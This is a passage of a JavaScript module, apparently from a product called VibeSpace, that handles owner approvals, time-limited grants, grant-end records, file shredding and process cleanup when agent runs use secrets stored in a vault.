  tool_required: 'a wildcard host (like *.example.com) is scoped to the tool that uses it — name that tool with --tool',   // r2 (MAJOR 1): the owner's Save rule (vault-use-grants tool_required), asked before the card
});
const OWN_UNREAD_WORDS = 'what you stored before this conversation had its present id may be missing from this list: VibeSpace is still reading its Task Group list, which keeps the earlier ids of a conversation — list again in a few minutes';   // row B-c902
const OWN_NOT_SHOWN_WORDS = 'something stored under an id this conversation may have had before is not in this list: nothing shows that this conversation stored it. Store it again to use it here, or ask the user to share it with this conversation';
const named = (code, extra = {}) => (MORE_WORDS[code] ? { ok: false, code, words: MORE_WORDS[code], ...extra } : VR.refusalOf(code, extra));
const NO_ALWAYS = Object.freeze({
  shell: 'a shell\'s whole script is its shape',
  interpreter: 'an interpreter runs a program this card cannot read',
  'unknown-destination': 'where this tool sends what it reads is unknown',
  'opaque-route': 'where it is routed (a proxy, an ssh ProxyCommand, a config directive) cannot be told from the command',
  'runs-project-code': 'it runs the project\'s own code (package scripts, setup files, a Dockerfile)',
  'config-file': 'it reads a config file this card cannot show',
  'program-writable': 'the program sits where an agent could have written it',
  'another-host': 'a minted value goes to another host one host at a time',   // lane vault-agent-own
});
// lane vault-use-grants round 6 (MINOR item 3 + MAJOR item 4): the run card's «Always» switch line — ONE i18n key (the client
// localizes every card detail line through t(), zh + ja below), not a hard-coded English+Chinese string. It says «Always»
// opens the entry for THIS conversation only: the grants the owner paused with an OFF stay paused.
const ALWAYS_SWITCH_LINE = '«Always» (with the second password) also turns on «Usable by agent runs» for this entry — it opens it for THIS conversation; any grants you paused stay paused.';
// lane vault-standing-request (the owner 2026-10-30: «发往 未知 … 不提供「总是允许」» on four cards in two minutes): a command whose
// destination the hub cannot read is offered «Always (this command)» — a standing grant on the COMMAND SHAPE (the program's real
// path + its script / first argument). ONE fixed i18n key (the client localizes the card's detail lines through t()).
const COMMAND_ALWAYS_LINE = 'VibeSpace cannot see where this program sends the secret; «Always (this command)» means you trust this command itself. A changed program or script asks again.';
// r7 (lane vault-standing-request — the owner 2026-10-31 on a card that offered no «Always» because the hub could not read where
// `bash -c '… curl …'` sends the key: 「以后对于这种情况，不清楚发往何处的话，就允许我直接给agent … 1个小时授权吧 … 你可以每次自动允许也弹个
// notification，但不常驻到inbox。」): WHERE THE CARD CANNOT OFFER A HOSTS «ALWAYS», a THIRD answer «Allow for 1 hour» — a WINDOW scope
// (src/vault-use-grant.js) on THIS conversation's member of every entry of the run: any run until the press + WINDOW_MS. Every
// run it admits pops ONE notice on every open client (server.js serverNotice, a key per use — the road de-dupes by key) and
// files NOTHING in For you; the receipts (the use line, the row's «used N×») are the durable record. ONE fixed i18n key each.
// r8 (主开发's acceptance of r7, MINOR 3 — the window's lines counted against DETAIL_MAX, so a run the base drew a card for was
// refused card_too_long, not even Allow once): THE WINDOW'S WORDS RIDE THEIR OWN BOUNDED FIELD — `facts.window` (its end, the
// entries, what it replaces, the switch it turns on; ≤ WINDOW_FACTS_MAX), worded by every client (foryou-actions windowWords) —
// never the card's `detail`: its bound is the base's again. A card whose window words could not be filed whole (the store
// dropped its facts) offers no «Allow for 1 hour» — the client draws it only beside its words, the press checks them.
const WINDOW_FACTS_MAX = 4000;
const WINDOW_USE_NOTICE = '{who} used “{entry}” under your 1-hour approval ({left} min left) — {program} → {where}';
const WINDOW_USE_NOTICE_UNKNOWN = '{who} used “{entry}” under your 1-hour approval ({left} min left) — {program} → destination unknown';

// THE ENGINE'S ENTRY-CLASS CHECK (decision ⑤ — the second of two that say no, beside the model's ownDoorOf): the stores whose
// rows a person may open for runs, by THIS file's own table; every other store's class is named; a sign-in token's kind is
// never runnable wherever it sits
const RUN_CLASS = Object.freeze({ mounts: 'storage', 'app-secrets': 'app-login' });
const NEVER_CLASS = Object.freeze({ accounts: 'login', integrations: 'channel', channels: 'channel', passkeys: 'passkey', automation: 'automation', secrets: 'pairing' });
const NEVER_KINDS = Object.freeze(['long-lived-oauth-token', 'session-token']);
/** A reference (and its row) → { cls, runnable, door? }. */
function classOf(ref, row = null) {
  if (!ref) return { cls: 'unknown', runnable: false };
  const modelDoor = VR.ownDoorOf(ref);
  if (modelDoor) return { cls: NEVER_CLASS[ref.store] || 'unknown', runnable: false, door: modelDoor };
  if (VR.agentScopeOf(ref)) return { cls: 'agent-entry', runnable: true };   // an AGENT's own entry (lane vault-mint-put: mint / put) — the owner opens it like any other; only its conversation may use it
  if (VR.isFreeEntry(ref.store, ref.entry, ref.field)) return { cls: 'secret', runnable: true };   // lane vault-paste-request: a free entry (`secret:<id>`) — the owner opens it (the switch, a grant, a paste for the asker)
  if (VR.isKeyFile(ref.store, ref.entry, ref.field)) return { cls: 'file', runnable: true };   // lane lg-vault-file: the owner's FILE (`keyfile:<id>`) — opened like a free entry, used as a file only
  if (!Object.prototype.hasOwnProperty.call(RUN_CLASS, ref.store)) return { cls: NEVER_CLASS[ref.store] || 'unknown', runnable: false, door: 'no run door (a store this door does not open)' };
  if (row && NEVER_KINDS.includes(row.kind)) return { cls: 'login', runnable: false, door: 'a sign-in token is never referenced by a run' };
  return { cls: RUN_CLASS[ref.store], runnable: true };
}

/** THE atomic persistence law: tmp opened `wx` 0600, fsync, rename. */
function writeJsonAtomic(file, obj) {
  const tmp = `${file}.tmp-${process.pid}-${crypto.randomBytes(4).toString('hex')}`;
  const fd = fs.openSync(tmp, 'wx', 0o600);
  try { fs.writeSync(fd, JSON.stringify(obj, null, 1) + '\n'); try { fs.fsyncSync(fd); } catch { /* best effort */ } } finally { fs.closeSync(fd); }
  try { fs.renameSync(tmp, file); } catch (e) { try { fs.unlinkSync(tmp); } catch { } throw e; }
}
// r1436 (the sweep's smalls): THE OVERWRITE IS BOUNDED. The one-level shred runs on the loop (a run's end, the boot's sweep), so a
// file over SHRED_OVERWRITE_MAX is unlinked WITHOUT the overwrite: never a value of the door's (a run file is one template of at most
// TEMPLATE_MAX = 64 KB with its values put in), only what the run's program left beside them — each file's overwrite stays ≤ 1 MiB
const SHRED_OVERWRITE_MAX = 1024 * 1024;
/** Overwrite a run file's bytes and unlink it (never through a link); a file over SHRED_OVERWRITE_MAX is unlinked as it is. */
function shredFile(file) {
  try {
    const st = fs.lstatSync(file);
    if (st.isFile() && st.size > 0 && st.size <= SHRED_OVERWRITE_MAX) { const fd = fs.openSync(file, fs.constants.O_WRONLY | (fs.constants.O_NOFOLLOW || 0)); try { fs.writeSync(fd, crypto.randomBytes(st.size), 0, st.size, 0); try { fs.fsyncSync(fd); } catch { } } finally { fs.closeSync(fd); } }
  } catch { /* gone, or not ours to write: unlinked below all the same */ }
  try { fs.unlinkSync(file); } catch { }
}
/** A small regular file, read bounded through ONE fd (never through a link, never a FIFO's wait, never past `max`). */
function readBounded(file, max) {
  const fd = fs.openSync(file, fs.constants.O_RDONLY | (fs.constants.O_NOFOLLOW || 0) | (fs.constants.O_NONBLOCK || 0));
  try {
    const st = fs.fstatSync(fd);
    if (!st.isFile()) throw Object.assign(new Error('not a regular file'), { code: 'ENOTREG' });
    if (st.size > max) throw Object.assign(new Error('too large'), { code: 'EFBIG' });
    const b = Buffer.alloc(st.size);
    readWholeSync(fd, b, 0, st.size, null, 'a vault run file');   // r7700 / r7717: the whole file or «not read» (ESHORTREAD, as its other refusals)
    return b;
  } finally { fs.closeSync(fd); }
}
/** THE MARK's end: every process whose environ carries `VS_RUN_MARK=<mark>` of one of `marks` (a run's descendant that left its group —
 *  setsid, a double fork, a child its hub did not live to end) is SIGKILLed — found by a FRESH walk of the machine's processes, its
 *  environ the proof. ROW B-6bb9: the walk is no longer this process's own reading: such a read takes the memory lock of the process it
 *  reads, and one that is held holds its reader. It is src/mark-carriers.js: its own process, ended at its bound, a process in
 *  uninterruptible sleep never read; each it found is proven again by its pid AND its start at the signal. `since`: the
 *  start of the run's child (at a start of the hub, of the hub that left the run) — nothing older can carry the mark. As long as a walk
 *  found one, it is walked again (≤ ENDS_MAX): what the found ones started meanwhile.
 *  → { n: how many, unread: '' | words: what could not be read just now, so something may still run, refused: how many processes started
 *  since then refuse to be read at all (a later look reads them no better, and they were never read: said, not looked for again) }. */
const ENDS_MAX = 3;
function endFound(rows, ended, opts) {
  let n = 0;
  for (const id of rows) if (PI.signalIdentity(id, 'SIGKILL', { what: 'a process a vault run left', ...opts }).ok) { n++; ended.add(`${id.pid}:${id.starttime}`); }
  return n;
}
async function endMarked(marks, opts = {}) {
  const ended = new Set(), entries = marks.map((m) => `${MARK_ENV}=${m}`);
  let w = { rows: [], unread: '', refused: 0 };
  for (let k = 0; k < ENDS_MAX; k++) { w = await MC.carriersOf(entries, opts); if (!endFound(w.rows, ended, opts) || w.unread) break; }
  return { n: ended.size, unread: w.unread, refused: w.refused };
}
/** the same at the process's own exit: one look, waited for (mark-carriers.js EXIT_MS) */
function endMarkedAtExit(marks, opts = {}) { const ended = new Set(), w = MC.carriersAtExit(marks.map((m) => `${MARK_ENV}=${m}`), opts); endFound(w.rows, ended, opts); return { n: ended.size, unread: w.unread }; }
/** r1275 (2): one entry of a run folder — a file is shredded; a FOLDER the run's program made is shredded ONE level down (its files
 *  overwritten and unlinked, then the folder removed once that left it empty); anything deeper stays and keeps the run folder MARKED
 *  (judged again at every start), as the kb says. */
function shredEntry(p) {
  let st = null;
  try { st = fs.lstatSync(p); } catch { return; }
  if (!st.isDirectory()) { shredFile(p); return; }
  let inner = [];
  try { inner = fs.readdirSync(p); } catch { }
  for (const n of inner) shredFile(path.join(p, n));
  try { fs.rmdirSync(p); } catch { }
}
/** `keepMark` (row B-6bb9): everything but the door's own mark goes — a run whose leftovers could not all be looked for */
function shredDir(dir, { keepMark = false } = {}) {
  let names = [];
  try { names = fs.readdirSync(dir); } catch { }
  // r1152: the door's MARK goes LAST — a hub ended mid-shred (a kill, a crash) leaves a folder that still carries its mark, so the
  // next start's sweep (which judges only a marked folder) finishes the job; shredded first, its values would be left unmarked forever
  for (const n of names) if (n !== OWNER_FILE) shredEntry(path.join(dir, n));
  // r1213 (a): …and only when NOTHING ELSE is left (the folder read again): a file whose unlink failed, or what the run's program
  // left deeper than shredEntry's one level (or a sub-folder it made unreadable), keeps the folder MARKED, so every later start's
  // sweep judges it again — never an unmarked folder with something in it, which the law would keep for ever
  if (keepMark) return;
  let left = null; try { left = fs.readdirSync(dir); } catch { left = null; }
  if (left && left.length === 1 && left[0] === OWNER_FILE) shredFile(path.join(dir, OWNER_FILE));
  try { fs.rmdirSync(dir); } catch { }
}
/** The command as a shell would read it back — the card, the audit (references stay references). */
const quote = (a) => (/^[\w@%+=:,./~^-]+$/.test(a) ? a : `'${String(a).replace(/'/g, `'\\''`)}'`);
const cmdText = (argv) => argv.map(quote).join(' ');
const utf8Head = (s, n = HEAD_MAX) => { const b = Buffer.from(String(s || ''), 'utf8'); return b.length <= n ? String(s || '') : b.subarray(0, n).toString('utf8').replace(/�$/, '') + '…'; };
/** secret-shapes over a long text: windows of ≤ INPUT_MAX characters, each cut at a line end (the rule bounds its input). */
function redactLong(text) {
  let out = '', n = 0, i = 0;
  const t = String(text || '');
  while (i < t.length) {
    let j = Math.min(t.length, i + SS.INPUT_MAX);
    if (j < t.length) { const nl = t.lastIndexOf('\n', j - 1); if (nl > i) j = nl + 1; }
    const r = SS.redactSecrets(t.slice(i, j));
    out += r.text; n += r.redacted; i = j;
  }
  return { text: out, redacted: n };
}

/**
 * @param {object} o
 * @param {string} o.dataDir
 * @param {object} o.vault       src/server/vault-engine.js (state, epoch, macOf, audit, noteUse, blocked, onLock)
 * @param {Object<string, () => ({ vaultRows, vaultReveal } | null)>} o.sources  the Vault window's per-store getters (vault-contents)
 * @param {object} [o.userTodos] the For-you store (the card)
 * @param {() => object} [o.agentEnv]  the sanitized base env of an agent's child (src/agent-env.js over the hub's env)
 * @param {() => ('cluster'|'local')} [o.instanceKind]
 * @param {(conversationId: string) => boolean} [o.liveOf]  is the asking conversation still running
 * @param {function} [o.windows]  row B-0b2c: () → [{ scope, conv }], the windows that run now and the conversation each shows (null: none of its own yet); none handed in: `liveOf` alone
 */
/** B-7f18: lower a vault run's child `by` steps below the hub's own niceness (at most 19). On Linux a niceness is per THREAD
 *  (setpriority on a pid moves its main thread only; a thread or child takes its creator's), and a runtime may start threads before
 *  the set (Go's own, microseconds after exec) — so the threads /proc lists for it a moment later (an async read, off the loop) are
 *  set too: what is left is a thread born between that read and its set. */
function lowerRun(pid, by) {
  const n = Math.min(19, os.getPriority() + by);
  os.setPriority(pid, n);
  if (process.platform === 'linux') fs.readdir(`/proc/${pid}/task`, (e, tids) => { if (e) return; for (const t of tids) { const tid = Number(t); if (tid > 0 && tid !== pid) { try { os.setPriority(tid, n); } catch { } } } });
}
function create({ dataDir, vault, sources = {}, userTodos = null, agentEnv = () => ({ ...process.env }), instanceKind = () => 'local', policy = () => null,
  placeOf = () => null,   // row B-5418: (a conversation) → where it stands in its team (src/server/team-facts.js askerPlaceOver)
  liveOf = () => true, windows = null, runRoot = () => process.env.XDG_RUNTIME_DIR || os.tmpdir(), home = os.homedir(), tmpDir = os.tmpdir(),
  now = () => Date.now(), log = () => {}, spawnImpl = spawn, killGraceMs = KILL_GRACE_MS, pipeGraceMs = PIPE_GRACE_MS,
  scrubWorkerFile = SCRUB_WORKER_FILE, scrubSteps = null, scrubSilenceMs = SCRUB_SILENCE_MS,   // THE SCAN OFF THE LOOP: the worker, its planted figures and its silence bound (a suite's seams — the product keeps the file, the module's figures and 10 s)
  spawnPriority = () => null,   // B-7f18: () → src/server/spawn-priority.js priorityFor's answer (its `priority.by` = the step below the hub); none = the hub's own
  procOpts = {}, lookAgainMs = LOOK_AGAIN_MS,   // row B-6bb9: a suite's stand-in process folder ({ procRoot }), and when a run's mark is looked for once more
  lowerImpl = lowerRun,   // B-7f18: the run's child set `by` below the hub (a suite's seam)
  timers = { set: (fn, ms) => setTimeout(fn, ms), clear: (h) => clearTimeout(h) }, randomBytes = crypto.randomBytes, fileReadMs = FILE_READ_MS,
  storeRetry = { firstMs: 30000, maxMs: 300000, missingMs: 1000 },   // 主开发 r2920: the held store's read again (src/store-read.js retryDelay) and the once-more read of a «missing» after it
  namesNow = null,   // row B-c902: ([{ id, at, kept }]) → what the conversations called so then are called now ([{ id }], in that order) | null: not known just now (groups-hold namesOver); none wired: by its present ids alone
  useGrants = null, useFacts = () => null, groupNameOf = null,   // the chain's cure (B): a group id → its belted name (tasks.lineageNameOf)
  writer = null,   // the store writer of the run list and of the grant ends (THE store writer when none is handed in)
  bookMs = BOOK_MS,   // row B-574d: how long a run waits till the judge's count of the hour is on the disk
  entryMax = 256,   // B-be21: the run list's bound (a suite seam — the product keeps 256)
  notice = () => 0,   // r7: server.js serverNotice (key, text, {level, i18n}) → how many open clients got it — the 1-hour window's per-use toast
  policyJudge = null, policyOn = () => false,   // lane vault-use-grants (R4): (parts, {policy, memo}) → the decision engine's judge answer; the switch vault.policyJudge   // lane vault-use-grants: the vault-use writer (src/server/vault-use-grants.js) + a caller's admission facts ({conversationKeys, groupIds, groupsUnreadable})
  isRootOwned = rootOwnedNoWrite, toolDigest = sha256Fd, sealDir = sealDirReal, hasProcFd = HAS_PROC_FD, toolSealed = sealedToolReal, probeGit = probeGitReal } = {}) {   // round 12/13/14: the ownership predicate, the fd-digest hasher, the PATH realpath-sealer, the tool-sealed (chain root-owned + fstat) check, the git-on-seal probe — injectable test seams (defaults are the real checks)
  if (!dataDir || !vault) throw new TypeError('vault-run-door: dataDir and vault are required');
  const FILE = path.join(dataDir, STORE_FILE);
  const asks = new Map();      // askId → the card up
  const byPair = new Map();    // `${conv}\n${shapeKey}` → askId (ONE card per conversation × shape)
  const settled = new Map();   // askId → 'settled' | 'expired' (a second answer says which)
  const seen = new Map();      // pair → at — the owner allowed this shape once, THIS unlock (a local instance asks no more)
  const shortAlways = new Map(); // pair → until — an 8-hour «always» (memory only: a lock ends it)
  const hostPasses = new Map();  // lane vault-agent-own: `${scope}\n${entry id}\n${host}` → { scope, id, host, at } — the owner let a minted value go there (a lock ends it)
  const lateOnce = new Map();    // lane vault-agent-own r20b: pair → { until, entries, askId } — a LATE «allow once» (the owner answered after the 60 s); the agent's NEXT run of this shape passes once with no card, consumed then (memory only, a lock ends it — beside shortAlways)
  const lateAsks = new Map();    // askId → lq — an EXPIRED run card the owner may still answer (allow once / deny) for 24 h (the agent's run already returned ask_expired)
  const latePair = new Map();    // pair → askId — the one open late card for a (conversation, shape), so a second run re-asks it, never a second card
  const lateByShape = new Map();  // round 23: `${sessionKey}\n${shapeId}` → askId — the restart fallback for the one-card bound (reconcile has the item's sessionKey + action.shapeId but not the live pair key)
  const runs = new Set();      // the children running now
  // lane lg-vault-file (the U1a cure): a run between its cap check and its spawn now AWAITS (a file read off the main loop, its mask
  // built in slices) — it holds its slot here meanwhile, so the caps still count it (round 14: 20 parallel runs ⇒ exactly 4 spawn)
  const holds = new Set();
  // lane vault-manual-and-lock: an agent's REQUESTS (one For-you ask each, open until answered or the lock) and the GRANT ROWS
  // their answers write (memory only — the «always» rows' shape + once + purpose; a lock ends them all)
  const requests = new Map();  // askId → { askId, pair, scope, conv, sessionKey, who, ref, id, label, purpose, detail, askedAt, todoId }
  const reqByPair = new Map(); // `${scope}\n${entry id}` → askId (ONE open request per conversation × entry)
  const grants = new Map();    // `${scope}\n${entry id}` → { conv, key: null, entries: [id], until, once, at, by, askId, purpose }
  const reqQuiet = new Map();  // pair → until (a Deny / a dismissed card: no new card for that pair for 10 minutes)
  let asking = { id: null, n: 0, quiet: false, batch: false };   // B-4934: the «N conversations are asking» notice (its item, its count, set aside by the owner)
  let db = null, dbEpoch = -1;
  let lockGen = 0, lockedAt = 0, bootSealMs = 0, gitOnSeal = null, sealedDirs = [];   // round 14/15: a lock epoch (restoreOnce never restores a once-grant across a lock) + the boot-computed seal facts (the sealed PATH's ms, dirs, whether git is on it)
  const digestMemo = new Map();   // round 15: fd digest keyed by inode identity `${dev}:${ino}:${size}:${mtimeMs}:${ctimeMs}` ⇒ Promise<sha> — one hash per tool change, shared by concurrent callers
  const hubIdentity = (() => { try { return PI.identityOf(process.pid); } catch { return null; } })();   // written into every run folder (the boot sweep's proof)
  const vaultState = () => { try { return vault.state(); } catch { return 'locked'; } };
  const audit = (event, line) => { try { vault.audit(event, line); } catch (e) { log(`the audit line could not be written (${e.message})`); } };
  /** A GRANT'S END IS WRITTEN ON ITS RECORD (lane wake-approve-card r6 — 主开发: «a card's state follows the grant's life»; the
   *  record was a decision log that never fell: «allowed by you for 8 h · 09:38» at +9 h, +3 d and after a lock). The use check
   *  reads the grant rows below (memory: `until`, a lock clears them); the request's For-you record carries the grant's facts
   *  (`resolvedFact.grantedFor`, `until`) and, here, its END — a lock ('lock'), the entry's switch OFF ('revoked'), a
   *  once-grant's run ('used'), its 8 hours ('time'), a restart (the vault locks at each start: 'restart') — through the
   *  store's noteFact (the first end stands). The card, the tray and the window read it through foryou-actions grantLifeOf. */
  const endTimers = new Map();   // pair → the timer that ends the grant at its `until`
  /** B-a14b: THE GRANTS THAT ENDED, per conversation × entry — ≤ ENDED_MAX, read back for ENDED_MS: the run after an end says the
   *  end (grant_expired, VR.endedWhy), `uses` lists them («ended», how to ask again); a new grant of the pair or the owner's
   *  switch-off (its own words: entry_not_runnable) drops the record. 主开发 r542: a RESTART KEEPS THEM — data/vault-grant-ends.json
   *  (no value: a conversation, an entry id, when, how, the purpose's words), written through THE store writer (0600, paced) and read
   *  once at the start through THE STORE READ and its hold (r3002 (d), below). */
  const ENDED_MS = 24 * 3600e3, ENDED_MAX = 200, ENDS_SAID = new Set(['time', 'used', 'lock', 'restart']);   // B-a14b's remainder (r1482): + a restart (the vault locks at each start)
  const endedGrants = new Map();
  // r3230's reader table: an end TAKEN BACK while the ends are HELD (the entry deleted or switched off, a new approval of the pair) —
  // the held file's old record of it must not come back at the lift's merge: when, by entry and by pair, kept in MEMORY for the
  // hold's life (capped as the ends are, r3325) and forgotten once the ends read
  const goneEntriesHeld = new Map(), gonePairsHeld = new Map();
  const markGone = (m, k) => { m.delete(k); m.set(k, now()); while (m.size > ENDED_MAX) m.delete(m.keys().next().value); };
  const ENDS_FILE = path.join(dataDir, 'vault-grant-ends.json');
  const ENDS_VALID = (d) => !!d && typeof d === 'object' && Array.isArray(d.ends);
  // r3002 (d) — THE ENDS UNDER THE STORE-READ LAW, on src/store-read-hold.js (no hold of their own). The release HELD a read that
  // failed until the next start, and the ends made WHILE held were never folded in. Now: HELD, the file is read again off the loop
  // and nothing is written over it; every end made meanwhile lives in MEMORY for the hold's life (one journal line a hold says so,
  // with its count) and the lift MERGES the file's ends with them (a pair's newest end stands) and writes them once. A restart
  // before the lift loses them — news only: an end never opens a run, and the agent's list says «may miss an end» while held
  // (主开发 r3325: no side file — it brought states of its own). Torn bytes are kept aside once (the hold's copy), then the ends
  // start empty (the held ones kept). WHO REMOVES BY THIS STORE's SILENCE: nobody — an end is news only (the run refusal's «ended»
  // words: a grant whose end is not known is refused as any closed entry; the search: this file is the store's one reader)
  const heldSet = new Set();   // the pairs whose end was made while the ends are held (the hold's journal line counts them)
  let heldSaid = false;
  const endOf = (e, t0) => {
    if (!e || typeof e !== 'object' || typeof e.conv !== 'string' || typeof e.id !== 'string' || !ENDS_SAID.has(e.endedBy) || !(t0 - Number(e.endedAt) <= ENDED_MS)) return null;
    if (e.conv.length > 200 || e.id.length > 400) return null;   // a record kept WHOLE or not at all — ONE string for its key and its fields (wl932b4e8): a cut would put two pairs under one key
    const conv = e.conv, id = e.id;
    return { conv, id, endedAt: Number(e.endedAt), endedBy: e.endedBy, once: !!e.once, purpose: SS.redactSecrets(String(e.purpose || '')).text.slice(0, 400), grantAt: Number(e.grantAt) || 0 };   // the purpose through the request's own belt FIRST, then cut
  };
  /** read ends merged in: the pair's key as pairOf spells it; the NEWEST end of a pair stands (a held life's end over the file's) */
  const mergeEnds = (list) => {
    const t0 = now();
    for (const e of Array.isArray(list) ? list : []) {
      const r = endOf(e, t0); if (!r) continue;
      const k = `${r.conv}\n${r.id}`, had = endedGrants.get(k);
      if ((goneEntriesHeld.get(r.id) || 0) >= r.endedAt || (gonePairsHeld.get(k) || 0) >= r.endedAt) continue;   // r3230's reader table: taken back while held
      if (!had || !(had.endedAt > r.endedAt)) endedGrants.set(k, r);   // a tie: the later record stands (one file read in its order, as the release read it)
    }
    while (endedGrants.size > ENDED_MAX) endedGrants.delete(endedGrants.keys().next().value);
  };
  // r3104: THE TORN LIFT TOLD IN PLACE — the ends' damaged bytes kept aside (the hold's copy, by base name) and when: said beside the
  // ended list (the agent's `vibespace-vault uses`) for the 24 hours an end is news; written into the ends file so a restart says it too
  let endsLost = null;
  const lostOf = (d) => (d && typeof d.aside === 'string' && /^vault-grant-ends\.json\.corrupt-[\w.-]{1,80}$/.test(d.aside) && now() - Number(d.asideAt) <= ENDED_MS ? { name: d.aside, at: Number(d.asideAt) } : null);
  const endsHold = HOLD.create({
    file: ENDS_FILE, valid: ENDS_VALID, code: 'vault_grant_ends_unread', aside: (m) => `${ENDS_FILE}.corrupt-${m}`,
    words: (h) => `vault-grant-ends.json in VibeSpace's data folder could not be read (${h.code}); VibeSpace reads it again every few minutes. Nothing is written over it: the approvals that end meanwhile are kept in memory and folded in once it reads (a restart before then loses them — they are news only)`,
    log: (m) => log('data/' + m),
    onLift: (v, f) => { if (f && f.setAside) endsLost = { name: path.basename(String(f.setAside)), at: now() }; if (v && Array.isArray(v.ends)) mergeEnds(v.ends); if (heldSet.size) log(`data/vault-grant-ends.json read again: ${heldSet.size} end(s) kept in memory while it was held are folded in`); heldSet.clear(); heldSaid = false; goneEntriesHeld.clear(); gonePairsHeld.clear(); endsSave(); },
  });
  // r3230's reader table — A HIDDEN OVERRIDE, named (r3325): the ended map's OWN delete and set are wrapped. While the ends are held,
  // a delete marks its pair TAKEN BACK — every taking back of a pair passes it (a new approval, a standing one), and so do the bound's
  // trim and the 24-hour expiry (harmless: those records are dropped anyway) — so the held file's old record of it never comes back
  // at the lift; a set clears the mark (an end made anew — grantEnded deletes, then sets — stands) and, while held, counts the end
  // r3348: the set of pairs counted for the hold's journal line is capped as the ends are
  { const del = Map.prototype.delete, set = Map.prototype.set; endedGrants.delete = function (k) { if (endsHold.held()) markGone(gonePairsHeld, k); return del.call(this, k); }; endedGrants.set = function (k, v) { gonePairsHeld.delete(k); if (endsHold.held()) { heldSet.delete(k); heldSet.add(k); while (heldSet.size > ENDED_MAX) heldSet.delete(heldSet.values().next().value); } return set.call(this, k, v); }; }
  {
    let read;
    try { read = { text: readBounded(ENDS_FILE, STORE_MAX).toString('utf8') }; } catch (e) { read = { error: e }; }
    const a = SR.storeAnswer(read, { valid: ENDS_VALID });
    const st = endsHold.start(a);
    if (st === 'data') { mergeEnds(a.value.ends); endsLost = lostOf(a.value); }
  }
  /** the ends → their file, paced (the writer reads them when the write is due); HELD ⇒ nothing is written: the ends wait in memory
   *  for the lift (one journal line a hold, with its count — a restart before the lift loses them) */
  function endsSave() {
    try {
      if (endsHold.held()) { if (!heldSaid) { heldSaid = true; log(`data/vault-grant-ends.json is held: the approvals that end meanwhile are kept in memory (${heldSet.size} so far) and folded in once it reads — a restart before then loses them`); } return; }
      const w = writer || require('../store-writer.js').storeWriter();
      const body = () => JSON.stringify({ v: 1, ends: [...endedGrants.values()].filter((e) => now() - e.endedAt <= ENDED_MS), ...(endsLost && now() - endsLost.at <= ENDED_MS ? { aside: endsLost.name, asideAt: endsLost.at } : {}) });   // r3104: the torn copy's name rides the file for its 24 hours
      w.dirty(ENDS_FILE, { name: 'vault-grant-ends.write', produce: body, mode: 0o600 });
    } catch (e) { log(`the grant ends could not be handed to the writer (${e.message})`); }
  }
  const offTimeOf = (g, since = Number(g && g.at) || 0) => { let t = 0; for (const id of (g && Array.isArray(g.entries) ? g.entries : [])) { const o = offAt.has(id) ? (offAt.get(id) || 0) : 0; if (o && o >= since && o > t) t = o; } return t; };   // when the owner switched an entry of this grant (or late pass) OFF at or after `since` — its approval; 0: not since (B-a14b follow, r901)
  // B-a14b's remainder (the read): WHEN the owner last switched an entry OFF — this life's `offAt`, or (after a RESTART, memory gone)
  // the persisted switch store's last toggle (`touched[id]`, stamped on every toggle) when the entry is suspended now: an OFF that
  // came after an approval stays the owner's news across a restart (a restart end is never said over it). `touched` is an ORDERING
  // stamp (max(now, newest + 1)): after a clock step back an approval given after an OFF can read as before it — the end is then
  // hidden as entry_not_runnable, which errs safe (the entry IS off)
  const offSinceOf = (d, id) => Math.max(offAt.get(id) || 0, d && d.touched ? Number(d.touched[id]) || 0 : 0);
  // r1700 (2): the entries DELETED in this life (id → when): an end of a grant given before the delete is never written — a grant
  // given after it (an entry made again under the id) is written as any. And the once-grants a run SPENT whose run has not come
  // back yet (a delete ends their record «used» at the spend: nothing of theirs is live, their run is)
  const goneAt = new Map(), inFlight = new Set();
  // r1700 (1): a BURNED run (nothing ran) takes back the «used» its spend wrote — that approval's own end only
  // (the read) a NEW approval of a pair deletes the pair's end (no longer the news) — a once-grant of that pair whose run is in
  // flight ends on its record «used» at its spend first (the ends store keeps one end a pair; the record is that approval's own)
  // (r1825) its run RAN (a child started): «used» now; its spawn is failing (no child): the new approval's word when it comes back burned
  function endInFlight(scope, id) { for (const g of [...inFlight]) if (g && g.conv === scope && Array.isArray(g.entries) && g.entries.includes(id)) { if (g.ran) grantEnded(g, 'used'); else if (!g.pendingEnd) g.pendingEnd = { by: 'replaced', at: now() }; } }
  function unsayUse(g) {
    let n = 0;
    for (const id of (g && Array.isArray(g.entries) ? g.entries : [])) { const p = pairOf(g.conv, id), e = endedGrants.get(p); if (e && e.endedBy === 'used' && e.grantAt === (Number(g.at) || 0) && endedGrants.delete(p)) n++; }
    if (n) endsSave();
  }
  const offAt = new Map();   // entry id → when the owner last switched it OFF (≤ ENDED_MAX): an end of a grant given BEFORE that OFF is not the news
  function noteEnded(g, endedBy, endedAt) {
    if (!g || !g.conv || !Array.isArray(g.entries) || !g.entries.length || !ENDS_SAID.has(endedBy)) return;
    for (const id of g.entries) {
      if (offAt.has(id) && (offAt.get(id) || 0) >= (Number(g.at) || 0)) continue;   // the owner switched it OFF after this approval: the OFF is the news (its own words), never an end said after a restart
      if (goneAt.has(id) && (goneAt.get(id) || 0) >= (Number(g.at) || 0)) continue;   // r1700 (2): the entry was deleted after this approval — no end for an entry that is gone
      const p = pairOf(g.conv, id);
      endedGrants.delete(p);
      endedGrants.set(p, { conv: g.conv, id, endedAt: Number(endedAt) || now(), endedBy, once: !!g.once, purpose: g.purpose || '', grantAt: Number(g.at) || 0 });
    }
    while (endedGrants.size > ENDED_MAX) endedGrants.delete(endedGrants.keys().next().value);   // the oldest end goes first
    endsSave();
  }
  function endedOf(scope, id) {
    const e = endedGrants.get(pairOf(scope, id));
    if (!e) return null;
    if (now() - e.endedAt > ENDED_MS) { endedGrants.delete(pairOf(scope, id)); endsSave(); return null; }
    return e;
  }
  function grantEnded(g, endedBy, t = now()) {
    // B-a14b (the adversarial read): THE FIRST END STANDS — a switch-off, a spend or a lock ends a grant once; its 8-hour timer
    // firing later (it stays armed) must not write «its 8 hours ran out» over «revoked» / «used»
    if (g && g.endedBy) return;
    if (g && typeof g === 'object') g.endedBy = endedBy;
    const endAt = endedBy === 'time' ? g && g.until : endedBy === 'used' && g && g.spentAt ? g.spentAt : Math.min(t, Number(g && g.until) || t);   // «used» at the run that spent it (B-a14b)
    noteEnded(g, endedBy, endAt);
    if (!g || !g.todoId || !userTodos || typeof userTodos.noteFact !== 'function') return;
    try { userTodos.noteFact(g.todoId, { endedAt: endAt, endedBy }); } catch { }
  }
  function armGrantEnd(pair, g, onEnd = () => { if (grants.get(pair) === g) grants.delete(pair); }) {
    const old = endTimers.get(pair);
